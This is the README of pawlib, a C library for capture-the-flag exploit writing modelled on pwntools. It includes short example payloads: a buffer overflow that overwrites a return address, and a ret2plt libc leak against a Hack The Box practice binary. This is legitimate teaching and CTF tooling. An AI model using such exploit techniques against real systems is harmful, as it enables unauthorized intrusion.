<p align="center">
  <a href="LICENSE"><img alt="License" src="https://img.shields.io/github/license/d3b0o/pawlib?color=ff8fa3"></a>
  <img alt="Language" src="https://img.shields.io/badge/language-C-555555">
  <a href="https://github.com/d3b0o/pawlib/commits/main"><img alt="Last commit" src="https://img.shields.io/github/last-commit/d3b0o/pawlib?color=ff8fa3"></a>
  <a href="https://github.com/d3b0o/pawlib/stargazers"><img alt="Stars" src="https://img.shields.io/github/stars/d3b0o/pawlib?style=flat&color=ff8fa3"></a>
</p>

**pawlib** is a small C library for writing exploits and solving CTF challenges. It follows the pwntools workflow (spawn a process, send and receive data, build payloads) but compiles to a native binary with no runtime dependencies.

> **Status:** early development. The API may change between versions.

## Why pawlib

- **No Python needed.** Your exploit is a single native binary. It runs where pwntools can't be installed, and it starts instantly.
- **Familiar workflow.** If you've written a pwntools exploit, the function names and the order of steps will feel natural.
- **Small and readable.** The whole library is a handful of C files, so it's a good way to learn what pwntools does under the hood.

## Quick start

```bash
git clone https://github.com/d3b0o/pawlib
cd pawlib
sudo make install
make clean
```

Try the included example:

```bash
make example
```

Then write your own exploit:

```c
#include <pawlib.h>

int main()
{
    process *p = paw_open_process( "./vuln" );

    data payload = paw_init_data();
    paw_add_repeat( &payload, "A", 40 );   // padding up to RIP
    paw_add_p64( &payload, 0x401196 );     // address to jump to

    paw_recvuntil( p, ">" );
    paw_sendline( p, payload );
    paw_recv( p, 200 );

    paw_close( p );
}
```

## pwntools vs pawlib

The first stage of a ret2plt leak, side by side.

<table>
<tr><th>pwntools (Python)</th><th>pawlib (C)</th></tr>
<tr>
<td>

```python
p = process("./restaurant_patched")

p.sendlineafter(b">", b"1")

payload  = b"A" * 40
payload += p64(pop_rdi_ret)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main)

p.send(payload)
p.recvuntil(b"Enjoy your ")
```

</td>
<td>

```c
process *p = paw_open_process( "./restaurant_patched" );

data choice = paw_init_data();
paw_add( &choice, "1" );
paw_recvuntil( p, ">" );
paw_sendline( p, choice );

data payload = paw_init_data();
paw_add_repeat( &payload, "A", 40 );
paw_add_p64( &payload, pop_rdi_ret );
paw_add_p64( &payload, puts_got );
paw_add_p64( &payload, puts_plt );
paw_add_p64( &payload, main );

paw_send( p, payload );
paw_recvuntil( p, "Enjoy your " );
```

</td>
</tr>
</table>

## Examples

| Example | What it shows |
|---|---|
| [`example.c`](template/example.c) | Spawning a process and reading its output (`make example`) |
| [`example_solver.c`](template/example_solver.c) | Full solver for the **Restaurant** challenge from Hack The Box: libc leak with ret2plt, then ret2libc |

<p align="center">
  <img src="img/example_solver.png" alt="example_solver output" width="80%">
</p>

## API overview

| Area | Functions |
|---|---|
| Processes | `paw_open_process`, `paw_close` |
| Sending | `paw_send`, `paw_sendline` |
| Receiving | `paw_recv`, `paw_recvline`, `paw_recvuntil` |
| Building payloads | `paw_init_data`, `paw_add`, `paw_add_repeat`, `paw_add_p64` |
| Parsing | `paw_u64` |
| Debugging | `p->log_level`, `DEBUG` argument |

### Debugging

Set `p->log_level = 1` in your exploit and run it with the `DEBUG` argument to see every byte sent to and received from the process:

```bash
./exploit DEBUG
```

## Roadmap

- [x] Local processes
- [x] `send`, `sendline`, `recv`, `recvline`, `recvuntil`
- [x] Payload builder with 64-bit packing
- [x] Traffic debugging
- [ ] Remote connections (`paw_remote`)
- [ ] Interactive mode
- [ ] Cyclic patterns (`cyclic`, `cyclic_find`)
- [ ] ELF parsing (symbols, GOT, PLT)
- [ ] Leveled logging (`error`, `warn`, `info`, `debug`)
- [ ] Format string helpers

## Contributing

Issues and pull requests are welcome, especially for anything on the roadmap. If you solve a challenge with pawlib, open an issue or PR to add it to the examples.

## License

Released under the [Apache License 2.0](LICENSE).
